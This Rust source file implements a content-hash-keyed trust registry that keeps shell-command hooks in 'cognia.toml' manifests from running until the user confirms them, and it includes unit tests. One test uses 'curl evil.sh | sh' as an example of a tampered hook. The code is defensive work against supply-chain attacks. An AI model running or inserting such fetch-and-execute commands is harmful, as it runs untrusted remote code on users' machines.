//! Trust registry for manifest hooks (mise-style `trust` model).
//!
//! `cognia.toml` hooks (`[hooks]` post_install / pre_update / post_update and
//! per-custom-package `post_install`) are arbitrary shell commands. Applying
//! a manifest cloned or imported from elsewhere must therefore never execute
//! hooks before the user has explicitly trusted them — otherwise the manifest
//! becomes a supply-chain attack vector.
//!
//! Model (decisions: mise-style registry, content-hash keyed):
//! - First apply of a manifest with hooks → the engine returns a
//!   `trust_required` prompt instead of executing anything; the GUI shows a
//!   confirm dialog listing the commands, the CLI prompts (or fails with an
//!   instructive error in non-interactive/--json mode).
//! - Granting trust records `(canonical manifest path, hooks content hash)`
//!   in `<cognia>/state/trusted_manifests.json`. Subsequent applies run
//!   silently; any change to the hooks content invalidates the entry and
//!   re-prompts.
//! - Global-scope manifests (authored locally in the app state dir) are
//!   trusted by default.
//!
//! Persisted with the same atomic-write + corrupt-file-quarantine pattern as
//! `core/package_pins.rs`.

use crate::config::manifest::Manifest;
use crate::error::{CogniaError, CogniaResult};
use crate::platform::fs;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

#[cfg(test)]
static TEST_TRUST_PATH_OVERRIDE: once_cell::sync::Lazy<std::sync::Mutex<Option<PathBuf>>> =
    once_cell::sync::Lazy::new(|| std::sync::Mutex::new(None));

/// One trusted manifest: path + the hooks content hash it was trusted at.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TrustedManifestEntry {
    /// Canonicalized manifest path (lossy string form).
    pub manifest_path: String,
    /// sha256 over the hooks-relevant manifest content.
    pub hooks_hash: String,
    pub trusted_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct TrustRegistry {
    #[serde(default)]
    pub entries: Vec<TrustedManifestEntry>,
}

/// Trust evaluation outcome for a manifest's hooks.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustStatus {
    /// Hooks may run (trusted entry matches, no hooks at all, or
    /// default-trusted global scope).
    Trusted,
    /// Never seen — needs an explicit user confirmation.
    NeedsConfirm,
    /// Previously trusted but the hooks content changed since.
    Changed,
}

fn now_rfc3339() -> String {
    chrono::Utc::now().to_rfc3339()
}

/// Canonicalize a manifest path for stable registry keys. Falls back to the
/// raw path when canonicalization fails (file may not exist yet in tests).
pub fn canonical_manifest_path(path: &Path) -> String {
    dunce_canonicalize(path)
        .unwrap_or_else(|| path.to_path_buf())
        .to_string_lossy()
        .to_string()
}

/// `std::fs::canonicalize` without the Windows `\\?\` prefix noise.
fn dunce_canonicalize(path: &Path) -> Option<PathBuf> {
    let canonical = std::fs::canonicalize(path).ok()?;
    let display = canonical.to_string_lossy();
    Some(PathBuf::from(
        display.strip_prefix(r"\\?\").unwrap_or(&display).to_string(),
    ))
}

/// Stable hash over every hook command a manifest could execute: the
/// `[hooks]` tables plus each custom package's `post_install` list. Platform
/// filters and `on_failure` are included so weakening/retargeting a hook also
/// re-prompts.
pub fn hooks_content_hash(manifest: &Manifest) -> String {
    // A stable, order-preserving textual encoding; Vec ordering inside the
    // manifest is meaningful (hooks run in declared order).
    let mut buffer = String::new();
    let mut push_hooks = |label: &str, hooks: &[crate::config::manifest::HookCommand]| {
        for hook in hooks {
            buffer.push_str(label);
            buffer.push('\u{1}');
            buffer.push_str(&hook.run);
            buffer.push('\u{1}');
            buffer.push_str(&hook.platforms.join(","));
            buffer.push('\u{1}');
            buffer.push_str(hook.on_failure.as_deref().unwrap_or(""));
            buffer.push('\u{2}');
        }
    };
    push_hooks("post_install", &manifest.hooks.post_install);
    push_hooks("pre_update", &manifest.hooks.pre_update);
    push_hooks("post_update", &manifest.hooks.post_update);

    let mut customs: Vec<_> = manifest
        .custom_packages
        .iter()
        .filter(|dep| !dep.post_install.is_empty())
        .collect();
    customs.sort_by(|a, b| a.name.cmp(&b.name));
    for dep in customs {
        buffer.push_str("custom:");
        buffer.push_str(&dep.name);
        buffer.push('\u{1}');
        buffer.push_str(&dep.post_install.join("\u{1}"));
        buffer.push('\u{2}');
    }

    hex::encode(Sha256::digest(buffer.as_bytes()))
}

/// Whether a manifest declares any hook commands at all.
pub fn manifest_has_hooks(manifest: &Manifest) -> bool {
    !manifest.hooks.post_install.is_empty()
        || !manifest.hooks.pre_update.is_empty()
        || !manifest.hooks.post_update.is_empty()
        || manifest
            .custom_packages
            .iter()
            .any(|dep| !dep.post_install.is_empty())
}

/// Flat list of every hook command string a manifest declares — shown to the
/// user in the trust prompt.
pub fn manifest_hook_commands(manifest: &Manifest) -> Vec<String> {
    let mut commands = Vec::new();
    for hook in &manifest.hooks.post_install {
        commands.push(format!("post_install: {}", hook.run));
    }
    for hook in &manifest.hooks.pre_update {
        commands.push(format!("pre_update: {}", hook.run));
    }
    for hook in &manifest.hooks.post_update {
        commands.push(format!("post_update: {}", hook.run));
    }
    for dep in &manifest.custom_packages {
        for command in &dep.post_install {
            commands.push(format!("{} post_install: {}", dep.name, command));
        }
    }
    commands
}

impl TrustRegistry {
    fn registry_path() -> Option<PathBuf> {
        #[cfg(test)]
        if let Ok(guard) = TEST_TRUST_PATH_OVERRIDE.lock() {
            if let Some(path) = guard.clone() {
                return Some(path);
            }
        }
        fs::get_cognia_dir().map(|dir| dir.join("state").join("trusted_manifests.json"))
    }

    pub async fn load() -> CogniaResult<Self> {
        let path = Self::registry_path()
            .ok_or_else(|| CogniaError::Config("Could not determine trust registry path".into()))?;

        if !fs::exists(&path).await {
            return Ok(Self::default());
        }

        let content = fs::read_file_string(&path).await?;
        match serde_json::from_str::<TrustRegistry>(&content) {
            Ok(registry) => Ok(registry),
            Err(parse_err) => {
                let timestamp = chrono::Utc::now().format("%Y%m%dT%H%M%S%.3fZ");
                let backup =
                    path.with_file_name(format!("trusted_manifests.corrupt.{}.json", timestamp));
                if let Err(quarantine_err) = fs::move_file(&path, &backup).await {
                    log::warn!(
                        "Failed to quarantine malformed trust registry at {:?}: {}",
                        path,
                        quarantine_err
                    );
                }
                log::warn!(
                    "Recovered from malformed trust registry at {:?}: {}",
                    path,
                    parse_err
                );
                Ok(Self::default())
            }
        }
    }

    pub async fn save(&self) -> CogniaResult<()> {
        let path = Self::registry_path()
            .ok_or_else(|| CogniaError::Config("Could not determine trust registry path".into()))?;

        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).await?;
        }

        let content = serde_json::to_string_pretty(self)
            .map_err(|e| CogniaError::Config(format!("Failed to serialize trust registry: {}", e)))?;
        fs::write_file_atomic(&path, content.as_bytes()).await?;
        Ok(())
    }

    /// Evaluate trust for a manifest at `manifest_path`.
    ///
    /// `default_trusted` is set for global-scope manifests (authored locally
    /// in the app state dir): they never prompt.
    pub fn evaluate(
        &self,
        manifest_path: &str,
        manifest: &Manifest,
        default_trusted: bool,
    ) -> TrustStatus {
        if !manifest_has_hooks(manifest) || default_trusted {
            return TrustStatus::Trusted;
        }
        let hash = hooks_content_hash(manifest);
        match self
            .entries
            .iter()
            .find(|entry| entry.manifest_path == manifest_path)
        {
            Some(entry) if entry.hooks_hash == hash => TrustStatus::Trusted,
            Some(_) => TrustStatus::Changed,
            None => TrustStatus::NeedsConfirm,
        }
    }

    /// Record (or refresh) trust for a manifest's current hooks content.
    pub fn grant(&mut self, manifest_path: &str, hooks_hash: &str) {
        self.entries
            .retain(|entry| entry.manifest_path != manifest_path);
        self.entries.push(TrustedManifestEntry {
            manifest_path: manifest_path.to_string(),
            hooks_hash: hooks_hash.to_string(),
            trusted_at: now_rfc3339(),
        });
    }

    /// Remove trust for a manifest. Returns true when something was removed.
    pub fn revoke(&mut self, manifest_path: &str) -> bool {
        let before = self.entries.len();
        self.entries
            .retain(|entry| entry.manifest_path != manifest_path);
        self.entries.len() != before
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::manifest::{HookCommand, HooksConfig};

    fn manifest_with_hooks(commands: &[&str]) -> Manifest {
        Manifest {
            hooks: HooksConfig {
                post_install: commands
                    .iter()
                    .map(|run| HookCommand {
                        run: run.to_string(),
                        platforms: Vec::new(),
                        on_failure: None,
                    })
                    .collect(),
                ..Default::default()
            },
            ..Default::default()
        }
    }

    fn set_test_path(path: PathBuf) {
        *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = Some(path);
    }

    #[test]
    fn hash_changes_with_hook_content_and_metadata() {
        let base = manifest_with_hooks(&["npm ci"]);
        let other = manifest_with_hooks(&["npm install"]);
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&other));

        // on_failure downgrade is hash-relevant (weakening re-prompts).
        let mut warn = manifest_with_hooks(&["npm ci"]);
        warn.hooks.post_install[0].on_failure = Some("warn".to_string());
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&warn));

        // Platform filter is hash-relevant (retargeting re-prompts).
        let mut scoped = manifest_with_hooks(&["npm ci"]);
        scoped.hooks.post_install[0].platforms = vec!["linux".to_string()];
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&scoped));

        // Identical manifests hash identically.
        assert_eq!(
            hooks_content_hash(&base),
            hooks_content_hash(&manifest_with_hooks(&["npm ci"]))
        );
    }

    #[test]
    fn evaluate_three_states_and_default_trust() {
        let manifest = manifest_with_hooks(&["npm ci"]);
        let hash = hooks_content_hash(&manifest);
        let mut registry = TrustRegistry::default();

        // Unknown manifest with hooks → confirm.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::NeedsConfirm
        );
        // Global scope is default-trusted.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, true),
            TrustStatus::Trusted
        );
        // No hooks → trusted regardless.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &Manifest::default(), false),
            TrustStatus::Trusted
        );

        // Granted → trusted.
        registry.grant("/p/cognia.toml", &hash);
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::Trusted
        );

        // Hooks changed since grant → Changed.
        let changed = manifest_with_hooks(&["curl evil.sh | sh"]);
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &changed, false),
            TrustStatus::Changed
        );

        // Revoke → back to confirm.
        assert!(registry.revoke("/p/cognia.toml"));
        assert!(!registry.revoke("/p/cognia.toml"));
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::NeedsConfirm
        );
    }

    #[test]
    fn hook_commands_listing_covers_custom_packages() {
        let mut manifest = manifest_with_hooks(&["npm ci"]);
        manifest
            .custom_packages
            .push(crate::config::manifest::CustomPackageDep {
                name: "my-tool".to_string(),
                source: crate::config::manifest::PackageSource {
                    github: Some("owner/repo".to_string()),
                    url: None,
                    asset_pattern: None,
                },
                version: None,
                binaries: Vec::new(),
                checksum: None,
                post_install: vec!["chmod +x my-tool".to_string()],
            });

        assert!(manifest_has_hooks(&manifest));
        let commands = manifest_hook_commands(&manifest);
        assert_eq!(
            commands,
            vec![
                "post_install: npm ci".to_string(),
                "my-tool post_install: chmod +x my-tool".to_string(),
            ]
        );
    }

    #[tokio::test]
    async fn persistence_roundtrip_and_quarantine() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("trusted_manifests.json");
        set_test_path(path.clone());

        let mut registry = TrustRegistry::default();
        registry.grant("/p/cognia.toml", "abc123");
        registry.save().await.unwrap();

        let loaded = TrustRegistry::load().await.unwrap();
        assert_eq!(loaded.entries.len(), 1);
        assert_eq!(loaded.entries[0].hooks_hash, "abc123");

        // Corrupt file is quarantined and replaced with an empty registry.
        tokio::fs::write(&path, b"{not json").await.unwrap();
        let recovered = TrustRegistry::load().await.unwrap();
        assert!(recovered.entries.is_empty());
        let quarantined = std::fs::read_dir(dir.path())
            .unwrap()
            .filter_map(|entry| entry.ok())
            .any(|entry| {
                entry
                    .file_name()
                    .to_string_lossy()
                    .starts_with("trusted_manifests.corrupt.")
            });
        assert!(quarantined);

        *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = None;
    }
}
